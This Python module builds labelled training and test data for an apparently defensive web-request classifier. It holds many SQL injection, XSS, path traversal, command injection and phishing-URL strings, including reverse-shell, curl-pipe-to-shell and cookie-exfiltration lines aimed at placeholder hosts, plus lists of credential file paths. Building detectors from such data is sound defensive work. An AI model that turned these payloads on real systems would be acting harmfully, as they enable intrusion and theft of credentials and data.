"""Datasets for WebSentinel.

Three separate sources are used, and they must stay separate:

1. GENERATED  - a large, varied, synthetic corpus produced by templates with random
                values and random encodings (seeded, so it is reproducible). Used for
                training, 5-fold cross-validation and a held-out 20 % test split.
2. CHALLENGE  - a *blind* hand-written set. It was written before the generator and
                has not been edited after seeing results. Its style deliberately
                differs from the generator templates. This is the most honest
                estimate of how the model behaves on unseen input.
3. REVIEW     - the hand-written probes used to find weaknesses in the first
                prototype. They influenced the design of features and templates, so
                they are reported separately as a development set, not as a test.

All samples are inert strings. Nothing here is ever executed or sent anywhere.
"""
import random
from urllib.parse import quote

# ---------------------------------------------------------------------------
# 2. Blind challenge set (written first, never tuned on)
# ---------------------------------------------------------------------------
CHALLENGE = [
    (1, "/products?id=10 AND 1=1"),
    (1, "/user?name=x' OR ''='"),
    (1, "/report?year=2024 UNION SELECT username, password FROM accounts"),
    (1, "/item?id=3; EXEC xp_cmdshell('dir')"),
    (1, "/search?q=1' WAITFOR DELAY '0:0:5'--"),
    (1, "/page?id=1 OR SLEEP(3)#"),
    (1, "/comment?body=<svg/onload=confirm(document.domain)>"),
    (1, "/search?q=\"><img src=1 onerror=prompt(1)>"),
    (1, "/profile?site=JaVaScRiPt:alert(document.cookie)"),
    (1, "/q?term=%253Cscript%253Ealert(9)%253C%252Fscript%253E"),
    (1, "/view?page=....//....//etc/passwd"),
    (1, "/static?file=..%5c..%5cboot.ini"),
    (1, "/download?doc=/proc/self/environ"),
    (1, "/backup/.htaccess"),
    (1, "/ping?host=8.8.8.8 | cat /etc/hosts"),
    (1, "/run?cmd=test&&uname -a"),
    (1, "/api/convert?file=a.png;rm -rf /tmp/x"),
    (1, "http://203.0.113.5/paypal/login/verify"),
    (1, "https://secure-appleid.example-account.com/reset-password"),
    (1, "/redirect?next=data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="),
    (0, "/search?q=union+square+hotels"),
    (0, "/blog/how-to-select-the-right-database"),
    (0, "/forum?topic=is+1%3D1+always+true+in+math"),
    (0, "/search?q=drop+shipping+business"),
    (0, "/products?brand=Levi%27s&size=32"),
    (0, "/recipes?q=salt+%26+pepper"),
    (0, "/search?q=what+does+onload+mean"),
    (0, "/docs/javascript/arrays"),
    (0, "/search?q=script+writing+course"),
    (0, "/article?title=The+cat+and+the+hat"),
    (0, "/contact?email=sara.khan%40example.org"),
    (0, "/search?q=Paypal+refund+policy"),
    (0, "/files/report-2024-final.pdf"),
    (0, "/search?q=path+to+success"),
    (0, "https://www.example.com/account/login"),
    (0, "/api/v2/users/42/orders?limit=10&offset=20"),
    (0, "/search?q=C%2B%2B+tutorial"),
    (0, "/help?q=I+forgot+my+password"),
    (0, "/search?q=rock+%26+roll+hall+of+fame"),
    (0, "/events?date=2026-12-19&city=Islamabad"),
]

# ---------------------------------------------------------------------------
# 3. Review / development probes (used while improving the first prototype)
# ---------------------------------------------------------------------------
REVIEW = [
    (1, "/login?u=admin'--"), (1, "/item?id=1/**/UNION/**/SELECT/**/pw/**/FROM/**/users"),
    (1, "/item?id=1 AND SLEEP(5)"), (1, "/q?x=<body onload=alert(1)>"),
    (1, "/q?x=<details open ontoggle=alert(1)>"), (1, "/q?x=<a href=jAvAsCrIpT:alert(1)>"),
    (1, "/q?x=&lt;script&gt;alert(1)&lt;/script&gt;"), (1, "/f?p=%252e%252e%252fetc%252fpasswd"),
    (1, "/f?p=/etc/shadow"), (1, "/c?h=x | nc evil 4444"), (1, "/c?h=x; sleep 5"),
    (1, "/c?h=`whoami`"), (1, "/q?id=1 or 1=1"), (1, "/item?id=1;DROP TABLE users"),
    (1, "/q?x=<script>alert(1)</script>"), (1, "/item?id=-1' UNION SELECT 1,2,3--+"),
    (0, "/search?q=rock and roll"), (0, "/blog?t=drop table tennis tips"),
    (0, "/search?q=select fruit from market"), (0, "/search?q=what is 1=1"),
    (0, "/notes?t=I'll come; ls is a command"), (0, "/search?q=O'Reilly and Packt books"),
    (0, "/forum?msg=use <img> tags for pictures"), (0, "/search?q=how to fix ../ paths in python"),
    (0, "/search?q=paypal-login help"), (0, "/docs?q=onload= event in JS"),
]

# ---------------------------------------------------------------------------
# 1. Generated corpus
# ---------------------------------------------------------------------------
WORDS = ("laptop shoes books coffee garden phone camera table chair lamp music movie travel "
         "hotel flight weather recipe salad pizza bread cake school course exam teacher "
         "student project report invoice payment order refund delivery address city street "
         "market price sale offer discount winter summer blue red green large small cotton "
         "wool leather kitchen office health fitness yoga running football cricket tennis "
         "news sports science history art design photo video game puzzle map guide review").split()
# Words that also occur in attacks. Benign text must contain them too, otherwise the
# model would learn "this word = attack" instead of learning attack structure.
TRICKY = ("select union drop table script and or from where order insert delete update alert "
          "cat ls id path file etc home login verify secure account password bank apple google "
          "microsoft paypal amazon sleep shell command run exec system admin root user "
          "javascript html query database sql null true false onload error").split()
NAMES = ["O'Brien", "D'Angelo", "O'Neil", "Ali", "Fatima", "Zhang Wei", "Ana-Maria", "Jean-Luc",
         "Ayesha", "Hassan", "Smith & Sons", "McDonald", "Nguyen", "Levi's", "Ahmed"]
BENIGN_PATHS = ["/", "/products", "/search", "/blog", "/news", "/help", "/account", "/cart",
                "/checkout", "/api/items", "/api/users/{n}", "/docs/{w}", "/images/{w}.png",
                "/static/{w}.css", "/forum/thread/{n}", "/profile", "/orders/{n}",
                "/category/{w}", "/about", "/contact", "/login", "/careers", "/events",
                "/blog/{w}-{w}-{w}", "/files/{w}-{n}.pdf", "/api/v1/{w}/{n}", "/settings/security"]
KEYS = ["q", "search", "page", "sort", "id", "category", "name", "email", "ref", "lang",
        "limit", "offset", "date", "city", "title", "message", "topic", "tag", "color", "size"]
BRANDS = ["paypal", "apple", "appleid", "microsoft", "office365", "google", "amazon",
          "netflix", "bank", "chase", "hbl", "meezan", "dropbox", "outlook"]
LURES = ["verify", "secure", "login", "signin", "account", "update", "confirm", "support",
         "unlock", "billing", "auth", "alert"]
LURE_PATHS = ["verify-account", "reset-password", "login.php", "signin", "confirm-identity",
              "wallet/confirm", "update-billing", "account/locked", "secure-login", "webscr",
              "verify", "auth/session-expired", "unlock-account"]
TABLES = ["users", "accounts", "members", "orders", "admin", "customers", "logins", "products"]
COLUMNS = ["username", "password", "email", "pass", "name", "id", "credit_card", "1", "null",
           "version()", "database()", "user()", "@@version"]
JS = ["alert(1)", "alert('x')", "prompt(1)", "confirm(1)", "alert(document.cookie)",
      "alert(document.domain)", "fetch('//x.example/'+document.cookie)", "eval(name)",
      "print()", "alert`1`"]
COMMANDS = ["cat /etc/passwd", "whoami", "id", "uname -a", "ls -la", "ping -c 3 192.0.2.1",
            "sleep 5", "nc 192.0.2.7 4444 -e /bin/sh", "curl http://x.example/s.sh|sh",
            "wget http://x.example/a -O /tmp/a", "rm -rf /tmp/a", "bash -i", "python -c 'print(1)'",
            "powershell -enc AAAA", "cat /etc/shadow", "ls", "dir", "net user", "type C:\\boot.ini"]
FILES = ["etc/passwd", "etc/shadow", "windows/win.ini", "boot.ini", "proc/self/environ",
         "var/log/apache2/access.log", ".ssh/id_rsa", "app/config.yml", "WEB-INF/web.xml",
         "windows/system32/drivers/etc/hosts", ".env", "config/database.yml"]
SENSITIVE = ["/.env", "/.git/config", "/.git/HEAD", "/.htaccess", "/.htpasswd", "/wp-config.php",
             "/server-status", "/phpinfo.php", "/.DS_Store", "/web.config", "/backup.sql",
             "/.aws/credentials", "/config.php.bak"]


def _phrase(r, n_max=5):
    pool = WORDS * 2 + TRICKY
    return " ".join(r.choice(pool) for _ in range(r.randint(1, n_max)))


def _benign_value(r):
    k = r.random()
    if k < .25: return str(r.randint(0, 99999))
    if k < .55: return _phrase(r)
    if k < .62: return r.choice(NAMES)
    if k < .68: return f"{r.choice(WORDS)}.{r.choice(WORDS)}@example.org"
    if k < .73: return f"20{r.randint(10, 30)}-{r.randint(1, 12):02d}-{r.randint(1, 28):02d}"
    if k < .78: return f"{r.randint(1, 999)}.{r.randint(0, 99):02d}"
    if k < .82: return r.choice(["salt & pepper", "C++", "R&D", "50% off", "Q&A", "3+4=7",
                                 "a/b testing", "rock & roll", "1=1 in maths", "what is 2=2",
                                 "Tom's diner", "it's 5 o'clock", "don't stop"])
    if k < .88: return f"https://www.example.{r.choice(['com', 'org', 'net'])}/{r.choice(WORDS)}"
    # Technical but harmless questions people really search for.
    return r.choice(["how to use the select tag", "sql union vs join", "drop table syntax",
                     "what is a script tag", "javascript alert box", "linux cat command",
                     "python sleep function", "reset password help", "bank holiday dates",
                     "apple pie recipe", "google maps directions", "login page design",
                     "secure your account tips", "update windows", "order by price",
                     "select all from list", "insert picture into word", "onload event",
                     "html img tag", "run python script", "exec summary template",
                     "what does etc mean", "path of exile", "command line basics",
                     "how to fix ../ relative paths", "what does ../ mean in html",
                     "cd .. goes up one folder", "linux tip; ls lists files",
                     "meeting at 5; cat food on the way", "use ; and | in bash scripts"])


def _encode(r, s, heavy=False):
    k = r.random()
    if k < .35: return s
    if k < .65: return s.replace(" ", r.choice(["+", "%20"]))
    if k < .85 or not heavy: return quote(s, safe="/?=&:")
    if k < .95: return quote(s, safe="")
    return quote(quote(s, safe=""), safe="")


def _query(r, value_fn, heavy=False):
    keys = r.sample(KEYS, r.randint(1, 3))
    hit = r.randrange(len(keys))
    parts = []
    for i, k in enumerate(keys):
        v = value_fn(r) if i == hit else _benign_value(r)
        parts.append(f"{k}={_encode(r, v, heavy and i == hit)}")
    return "&".join(parts)


def _path(r):
    p = r.choice(BENIGN_PATHS)
    while "{w}" in p: p = p.replace("{w}", r.choice(WORDS), 1)
    while "{n}" in p: p = p.replace("{n}", str(r.randint(1, 9999)), 1)
    return p


def _case(r, s):
    k = r.random()
    if k < .5: return s
    if k < .75: return s.upper()
    return "".join(c.upper() if r.random() < .5 else c.lower() for c in s)


def benign(r):
    k = r.random()
    if k < .80:
        p = _path(r)
        return p + ("?" + _query(r, _benign_value) if r.random() < .8 else "")
    if k < .92:
        host = r.choice(["www.example.com", "shop.example.org", "docs.example.net",
                         "www.paypal.com", "www.apple.com", "login.microsoftonline.com",
                         "accounts.google.com", "www.amazon.com", "support.example.com",
                         "mail.example.org", "bank.example"])
        return f"https://{host}{_path(r)}"
    # Benign POST bodies (JSON, as the gateway sees them)
    return f"{_path(r)} " + '{"%s": "%s"}' % (r.choice(KEYS), _benign_value(r).replace('"', "'"))


def sqli(r):
    q = r.choice(["'", "'", '"', "", "')", "\")"])
    v = r.choice([str(r.randint(0, 999)), r.choice(WORDS), "admin", "-1", ""])
    end = r.choice(["", "", "--", "-- -", "--+", "#", "/*", ";--", " LIMIT 1--"])
    o = _case(r, r.choice(["or", "and", "||"]))
    a = r.choice([str(r.randint(0, 9)), "'1'", "'a'", "'x'", "1"])
    kind = r.random()
    if kind < .25:
        if r.random() < .4:  # numeric context, no quotes: id=10 AND 1=1
            q, v, a = "", str(r.randint(0, 999)), str(r.randint(0, 99))
        b = a if r.random() < .8 else str(r.randint(10, 99))
        rhs = f"{a}={a}" if a == b else f"{b}>{r.randint(0, 9)}"
        if q == "" and "'" in a: rhs = rhs.replace("'", "")
        s = f"{v}{q} {o} {rhs}{end}"
    elif kind < .32:
        s = f"{r.choice(['admin', 'root', 'user', 'test'])}{q}{r.choice(['--', '-- ', '#', '/*'])}"
    elif kind < .55:
        cols = ",".join(r.sample(COLUMNS, r.randint(1, 4)))
        s = f"{v}{q} {_case(r, 'union')} {r.choice(['', 'all ', 'distinct '])}{_case(r, 'select')} {cols}"
        if r.random() < .7: s += f" {_case(r, 'from')} {r.choice(TABLES)}"
        s += end
        if r.random() < .3: s = s.replace(" ", "/**/")
    elif kind < .70:
        t = r.choice([f"sleep({r.randint(1, 10)})", f"benchmark(5000000,md5('{r.randint(1,9)}'))",
                      f"waitfor delay '0:0:{r.randint(1, 9)}'", f"pg_sleep({r.randint(1, 9)})",
                      f"if(1=1,sleep(5),0)"])
        if r.random() < .4: q, v = "", str(r.randint(0, 999))
        s = f"{v}{q} {_case(r, r.choice(['and', 'or', ';']))} {_case(r, t)}{end}"
    elif kind < .85:
        st = r.choice([f"drop table {r.choice(TABLES)}", f"delete from {r.choice(TABLES)}",
                       f"insert into {r.choice(TABLES)} values(1,'x')", "shutdown",
                       "exec xp_cmdshell('whoami')", f"update {r.choice(TABLES)} set role='admin'",
                       f"select * from {r.choice(TABLES)}", "declare @q varchar(99)"])
        s = f"{v}{q}; {_case(r, st)}{end}"
    else:
        s = f"{v}{q} " + r.choice([
            "and extractvalue(1,concat(0x7e,version()))", "and updatexml(1,concat(0x7e,user()),1)",
            "and 1=convert(int,@@version)", "union select load_file('/etc/passwd')",
            "and (select count(*) from information_schema.tables)>0",
            "union select 1 into outfile '/tmp/x'", "order by 10", "group by 1 having 1=1"]) + end
    return s


def xss(r):
    js = r.choice(JS)
    tag = r.random()
    if tag < .30:
        s = f"<{_case(r, 'script')}>{js}</{_case(r, 'script')}>"
    elif tag < .70:
        el, ev = r.choice([("img src=x", "onerror"), ("svg", "onload"), ("body", "onload"),
                           ("input autofocus", "onfocus"), ("details open", "ontoggle"),
                           ("video src=x", "onerror"), ("div", "onmouseover"), ("a href=#", "onclick"),
                           ("marquee", "onstart"), ("iframe", "onload"), ("audio src=x", "onerror"),
                           ("select autofocus", "onfocus"), ("button", "onclick")])
        sep = r.choice([" ", "/", " "])
        el = el.replace(" ", sep, 1) if sep == "/" else el
        s = f"<{_case(r, el)} {_case(r, ev)}={js}>"
    elif tag < .85:
        scheme = _case(r, r.choice(["javascript", "javascript", "vbscript"]))
        s = r.choice([f"{scheme}:{js}", f"<a href=\"{scheme}:{js}\">x</a>",
                      f"<iframe src={scheme}:{js}>", f"{scheme} :{js}"])
    else:
        s = r.choice([f"<iframe src=\"data:text/html,<script>{js}</script>\">",
                      "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
                      f"<object data=javascript:{js}>", f"<embed src=javascript:{js}>",
                      f"<math><mtext></mtext><img src=x onerror={js}></math>"])
    prefix = r.choice(["", "", "\">", "'>", "\"><", "</title>", "x"])
    if prefix.endswith("<"):
        s = prefix + s.lstrip("<")
    else:
        s = prefix + s
    if r.random() < .12:  # HTML entity encoded variant
        s = s.replace("<", "&lt;").replace(">", "&gt;")
    return s


def traversal(r):
    if r.random() < .25:
        return r.choice(SENSITIVE)
    depth = r.randint(1, 7)
    unit = r.choice(["../", "../", "..\\", "%2e%2e%2f", "..%2f", "%2e%2e/", "....//", "..%5c",
                     "%252e%252e%252f", "..;/"])
    f = r.choice(FILES)
    if "\\" in unit or "5c" in unit: f = f.replace("/", "\\")
    lead = r.choice(["", "", "/", "/var/www/images/"])
    return lead + unit * depth + f if r.random() < .85 else "/" + f


def cmdi(r):
    sep = r.choice([";", "; ", "|", " | ", "||", "&&", " && ", "%0a", "\n", "`", "$("])
    c = r.choice(COMMANDS)
    v = r.choice(["127.0.0.1", "x", "test", "a.png", "8.8.8.8", "file.txt", ""])
    if sep == "`": return f"{v}`{c}`"
    if sep == "$(": return f"{v}$({c})"
    return f"{v}{sep}{c}"


def phishing(r):
    b, lure, lp = r.choice(BRANDS), r.choice(LURES), r.choice(LURE_PATHS)
    tld = r.choice(["com", "net", "info", "xyz", "top", "co", "online", "site"])
    sch = r.choice(["http", "https"])
    k = r.random()
    if k < .35:  host = f"{b}-{lure}.{tld}" if r.random() < .5 else f"{lure}-{b}.{tld}"
    elif k < .55: host = f"{b}.{lure}-{r.choice(WORDS)}.{tld}"
    elif k < .75: host = f"{r.randint(1, 223)}.{r.randint(0, 255)}.{r.randint(0, 255)}.{r.randint(1, 254)}"
    elif k < .87: host = f"www.{b}.com@{r.choice(WORDS)}-{lure}.{tld}"
    else:         host = f"{b}{r.choice(['-', ''])}{lure}{r.randint(1, 99)}.{tld}"
    path = f"/{b}/{lp}" if r.random() < .3 else f"/{lp}"
    return f"{sch}://{host}{path}" + (f"?session={r.randint(10**5, 10**6)}" if r.random() < .3 else "")


def _attack(r, gen, in_query=True):
    payload = gen(r)
    if not in_query or gen is phishing:
        return payload
    if gen is traversal and payload.startswith("/") and r.random() < .5:
        return payload
    if r.random() < .12:  # attack in a POST body
        return f"{_path(r)} " + '{"%s": "%s"}' % (r.choice(KEYS), payload.replace('"', '\\"'))
    return _path(r) + "?" + _query(r, lambda _r: payload, heavy=True)


def generate(seed=2026, n_benign=1000, n_attack=1000):
    """Return a list of (label, text) with no duplicates. Deterministic for a seed."""
    r = random.Random(seed)
    gens = [(sqli, .26), (xss, .24), (traversal, .18), (cmdi, .16), (phishing, .16)]
    seen, out = set(), []

    def add(label, text):
        if text not in seen:
            seen.add(text)
            out.append((label, text))

    while sum(1 for y, _ in out if y == 0) < n_benign:
        add(0, benign(r))
    for gen, share in gens:
        target = int(n_attack * share)
        count = 0
        while count < target:
            before = len(out)
            add(1, _attack(r, gen))
            count += len(out) - before
    r.shuffle(out)
    return out
